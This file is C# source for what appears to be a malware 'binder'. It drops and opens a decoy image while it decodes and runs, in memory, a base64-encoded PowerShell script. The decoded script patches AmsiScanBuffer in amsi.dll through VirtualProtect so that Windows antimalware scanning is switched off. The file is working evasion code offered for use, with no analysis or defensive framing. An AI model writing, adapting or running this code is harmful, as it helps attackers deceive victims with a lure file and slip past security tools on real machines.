using System;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Text;
using System.Management.Automation;
using System.Management.Automation.Runspaces;

namespace BinderProject
{
    class Program
    {
        static void Main(string[] args)
        {
            // Extract and open decoy.jpg
            string imgPath = Path.Combine(Path.GetTempPath(), "decoy.jpg");
            using (Stream s = Assembly.GetExecutingAssembly().GetManifestResourceStream("BinderProject.decoy.jpg"))
            using (FileStream fs = new FileStream(imgPath, FileMode.Create))
                s.CopyTo(fs);

            Process.Start(new ProcessStartInfo()
            {
                FileName = imgPath,
                UseShellExecute = true
            });

            // Base64 payload (copy from bypass.b64 here)
            string encodedPayload = @"ZnVuY3Rpb24gTG9va3VwRnVuYyB7DQpQYXJhbSAoJG1vZHVsZU5hbWUsICRmdW5jdGlvbk5hbWUpDQokYXNzZW0gPSAoW0FwcERvbWFpbl06OkN1cnJlbnREb21haW4uR2V0QXNzZW1ibGllcygpIHwgV2hlcmUtT2JqZWN0IHsgJC5HbG9iYWxBc3NlbWJseUNhY2hlIC1BbmQgJC5Mb2NhdGlvbi5TcGxpdCgnXFwnKVstMV0uRXF1YWxzKCdTeXN0ZW0uZGxsJykgfSkuR2V0VHlwZSgnTWljcm9zb2Z0LldpbjMyLlVuc2FmZU5hdGl2ZU1ldGhvZHMnKQ0KJHRtcD1AKCkNCiRhc3NlbS5HZXRNZXRob2RzKCkgfCBGb3JFYWNoLU9iamVjdCB7SWYoJC5OYW1lIC1lcSAiR2V0UHJvY0FkZHJlc3MiKSB7JHRtcCs9JH19DQpyZXR1cm4gJHRtcFswXS5JbnZva2UoJG51bGwsIEAoKCRhc3NlbS5HZXRNZXRob2QoJ0dldE1vZHVsZUhhbmRsZScpKS5JbnZva2UoJG51bGwsQCgkbW9kdWxlTmFtZSkpLCAkZnVuY3Rpb25OYW1lKSkNCn0NCg0KJHhhdmk9J0Ftc2knKydTY2FuJysnQnVmZmVyJw0KW0ludFB0cl0kZnVuY0FkZHIgPSBMb29rdXBGdW5jIGFtc2kuZGxsICR4YXZpDQoNCiRmdW5jQWRkckxvbmcgPSBbTG9uZ10kZnVuY0FkZHIgKyAzMw0KJGZ1bmNBZGRyMiA9IFtJbnRQdHJdJGZ1bmNBZGRyTG9uZw0KDQpmdW5jdGlvbiBnZXREZWxlZ2F0ZVR5cGUgew0KUGFyYW0gKFtQYXJhbWV0ZXIoUG9zaXRpb24gPSAwLCBNYW5kYXRvcnkgPSAkVHJ1ZSldIFtUeXBlW11dICRmdW5jLFtQYXJhbWV0ZXIoUG9zaXRpb24gPSAxKV0gW1R5cGVdICRkZWxUeXBlID0gW1ZvaWRdKQ0KJHR5cGUgPSBbQXBwRG9tYWluXTo6Q3VycmVudERvbWFpbi5EZWZpbmVEeW5hbWljQXNzZW1ibHkoKE5ldy1PYmplY3QgU3lzdGVtLlJlZmxlY3Rpb24uQXNzZW1ibHlOYW1lKCdSZWZsZWN0ZWREZWxlZ2F0ZScpKSxbU3lzdGVtLlJlZmxlY3Rpb24uRW1pdC5Bc3NlbWJseUJ1aWxkZXJBY2Nlc3NdOjpSdW4pLkRlZmluZUR5bmFtaWNNb2R1bGUoJ0luTWVtb3J5TW9kdWxlJywgJGZhbHNlKS5EZWZpbmVUeXBlKCdNeURlbGVnYXRlVHlwZScsICdDbGFzcywgUHVibGljLCBTZWFsZWQsIEFuc2lDbGFzcywgQXV0b0NsYXNzJyxbU3lzdGVtLk11bHRpY2FzdERlbGVnYXRlXSkNCiR0eXBlLkRlZmluZUNvbnN0cnVjdG9yKCdSVFNwZWNpYWxOYW1lLCBIaWRlQnlTaWcsIFB1YmxpYycsW1N5c3RlbS5SZWZsZWN0aW9uLkNhbGxpbmdDb252ZW50aW9uc106OlN0YW5kYXJkLCAkZnVuYykuU2V0SW1wbGVtZW50YXRpb25GbGFncygnUnVudGltZSwgTWFuYWdlZCcpDQokdHlwZS5EZWZpbmVNZXRob2QoJ0ludm9rZScsICdQdWJsaWMsIEhpZGVCeVNpZywgTmV3U2xvdCwgVmlydHVhbCcsICRkZWxUeXBlLCAkZnVuYykuU2V0SW1wbGVtZW50YXRpb25GbGFncygnUnVudGltZSwgTWFuYWdlZCcpDQpyZXR1cm4gJHR5cGUuQ3JlYXRlVHlwZSgpDQp9DQoNCiRvbGRQcm90ZWN0aW9uQnVmZmVyID0gMA0KJHZwPVtTeXN0ZW0uUnVudGltZS5JbnRlcm9wU2VydmljZXMuTWFyc2hhbF06OkdldERlbGVnYXRlRm9yRnVuY3Rpb25Qb2ludGVyKChMb29rdXBGdW5jIGtlcm5lbDMyLmRsbCBWaXJ0dWFsUHJvdGVjdCksIChnZXREZWxlZ2F0ZVR5cGUgQChbSW50UHRyXSwgW1VJbnQzMl0sIFtVSW50MzJdLCBbVUludDMyXS5NYWtlQnlSZWZUeXBlKCkpIChbQm9vbF0pKSkNCiR2cC5JbnZva2UoJGZ1bmNBZGRyMiwgMywgMHg0MCwgW3JlZl0kb2xkUHJvdGVjdGlvbkJ1ZmZlcikNCg0KJGJ1ZiA9IFtCeXRlW11dICgweDQ4LCAweDMxLCAweERCKQ0KW1N5c3RlbS5SdW50aW1lLkludGVyb3BTZXJ2aWNlcy5NYXJzaGFsXTo6Q29weSgkYnVmLCAwLCAkZnVuY0FkZHIyLCAzKQ0KDQokdnAuSW52b2tlKCRmdW5jQWRkcjIsIDMsIDB4MjAsIFtyZWZdJG9sZFByb3RlY3Rpb25CdWZmZXIp
";

            // Decode
            byte[] psBytes = Convert.FromBase64String(encodedPayload);
            string psScript = Encoding.UTF8.GetString(psBytes);

            // Run in memory (no drop)
            using (PowerShell ps = PowerShell.Create())
            {
                ps.AddScript(psScript);
                ps.Invoke();
            }
        }
    }
}
